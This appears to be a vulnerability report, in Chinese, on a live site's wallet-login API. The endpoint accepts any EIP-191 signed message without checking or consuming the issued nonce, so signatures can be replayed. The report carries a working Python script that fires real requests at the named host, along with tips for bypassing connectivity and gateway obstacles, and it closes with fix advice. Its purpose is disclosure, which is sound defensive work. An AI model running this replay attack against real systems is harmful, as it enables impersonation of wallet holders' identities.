# aeget.com /uc/p/oauth/wallet/valid：nonce/消息内容不校验 → 签名可重放

## 结论
钱包登录的验签只做两件事：`ecrecover(signature)` 得到地址，再与请求里的 `publicAddress` 比对。
它**不校验** `message` 是否等于 `POST /uc/p/oauth/wallet/nonce` 下发的随机 nonce，**也不消费 nonce**。
因此：

- 任意固定字符串的 EIP-191 签名都能通过（与 nonce 无关）；
- 同一份 `message + signature` 可无限重放；
- 换到的是 `code=0 / verified=true` 的 `ThirdWalletToken`（HS256，sub=ThirdWalletToken，exp 300s，同地址内层 uuid 恒定）。

影响受第三跳开关限制：`POST /uc/p/third/login` 当前全局关闭，钱包 token 还换不到平台会话。
一旦开关打开，任何泄露过的钱包签名（钓鱼页、dApp 登录签名、代理日志）都可被重放冒用该钱包的第三方身份。

## 前置条件
- 能访问 `https://aeget.com`（源站 443；DNS/CDN 不通时用 `--resolve` 固定源站）。
- 自控一把 secp256k1 私钥，本地离线生成即可，**不需要连任何链 RPC**、不需要账号/会话。

## 请求契约
三个接口都是 `application/x-www-form-urlencoded`，公共头建议带
`platform: web`、`lang: zh-CN`、`Tenantid: 4`。

1) `POST /uc/p/oauth/wallet/nonce`
   - body: `publicKey=0x<X||Y 64字节hex>`
   - 预期: `200 {"code":0,"msg":"success","data":"<6位随机数字>"}`，每次不同。

2) `POST /uc/p/oauth/wallet/valid`
   - body: `message=<任意串>`、`publicAddress=0x<地址>`、`signature=0x<EIP-191 personal_sign(message)>`、`publicKey=0x<X||Y>`
   - 预期: `200 {"code":0,"msg":"success","data":{"uuid":"...","verified":true,"token":"<JWT>"}}`
   - JWT payload: `{"sub":"ThirdWalletToken","exp":<now+300>,"user":"{...uuid...,verified:true,thirdType:WALLET}"}`

3) `POST /uc/p/third/login`
   - body: `token=<上一步 data.uuid>&loginType=WALLET`
   - 当前实测: `200 {"code":-1,"msg":"Third-party login is temporarily unavailable","data":null}`

## 复现脚本（python，需 pip install eth_account）
```python
import time, requests
from eth_account import Account
from eth_account.messages import encode_defunct

BASE = "https://aeget.com"
HDRS = {"platform": "web", "lang": "zh-CN", "Tenantid": "4"}
S = requests.Session()
S.trust_env = False          # 避免本机 HTTP 代理污染结论

acct = Account.create()      # 自控私钥，离线生成
addr = acct.address
pubkey = "0x" + acct._key_obj.public_key.to_bytes().hex()   # 64 字节 X||Y

# 1) 取 nonce（仅作对照，后面不用它）
r = S.post(f"{BASE}/uc/p/oauth/wallet/nonce",
           data={"publicKey": pubkey}, headers=HDRS, timeout=15, verify=False)
print("nonce:", r.status_code, r.text)
nonce = r.json().get("data")

# 2) 用与 nonce 完全无关的固定串签名
msg = "probe-fixed-string"                    # 关键：不是 nonce
sig = acct.sign_message(encode_defunct(text=msg)).signature.hex()
if not sig.startswith("0x"):
    sig = "0x" + sig
r = S.post(f"{BASE}/uc/p/oauth/wallet/valid",
           data={"message": msg, "publicAddress": addr,
                 "signature": sig, "publicKey": pubkey},
           headers=HDRS, timeout=15, verify=False)
print("valid:", r.status_code, r.text)        # 期望 code=0 verified=true
tok = r.json()["data"]["token"]

# 3) 原样重放，验证无 nonce 消费
time.sleep(1.4)
r2 = S.post(f"{BASE}/uc/p/oauth/wallet/valid",
            data={"message": msg, "publicAddress": addr,
                  "signature": sig, "publicKey": pubkey},
            headers=HDRS, timeout=15, verify=False)
print("replay:", r2.status_code, r2.text)     # 仍 code=0 即重放成立

# 4) 阴性对照：换地址应失败
r3 = S.post(f"{BASE}/uc/p/oauth/wallet/valid",
            data={"message": msg, "publicAddress": "0x" + "11" * 20,
                  "signature": sig, "publicKey": pubkey},
            headers=HDRS, timeout=15, verify=False)
print("mismatch:", r3.status_code, r3.text)   # 期望 {"code":-1,"msg":"wallet_sign_error"}
```

## 判据
- 正向：`/wallet/valid` 返回 `code=0`、`data.verified=true`、JWT `sub=ThirdWalletToken`。
- 重放：同一 `message+signature` 第二次仍 `code=0`（内层 `user.uuid` 不变，外层 `data.uuid` 会变）。
- 阴性对照必过：`publicAddress` 不匹配或签名翻 1 字节 → `{"code":-1,"msg":"wallet_sign_error"}`。
  只有阴性能打出错误，才能证明验签确实执行，缺陷只是**不绑定 nonce/消息**。

## 常见失败原因
- TLS：站点 TLS1.3 会被重置，需 `--tlsv1.2 --tls-max 1.2`。
- 解析/前置：DNS 或 CDN 不通时用 `--resolve aeget.com:443:<源站IP>` 直连。
- 头缺失：漏 `platform` / `lang` / `Tenantid: 4` 可能被网关拦。
- `publicKey` 填成 `0x` 地址而非 64 字节 `X||Y`。
- 签名口径错：必须签 `encode_defunct(text=message)`（EIP-191），不能直接签 message 的 keccak 或签 hex 字符串。
- 第三跳未开：`/uc/p/third/login` 回 `Third-party login is temporarily unavailable` 时，钱包身份换不到平台会话，此条到此为止。

## 修复建议（供报告用）
服务端应：① 把 nonce 与 `publicAddress`/会话绑定；② 验签前要求 `message` 严格等于该 nonce（或含 nonce+域名+时间戳的规范消息）；③ 一次性消费 nonce 并设短 TTL。
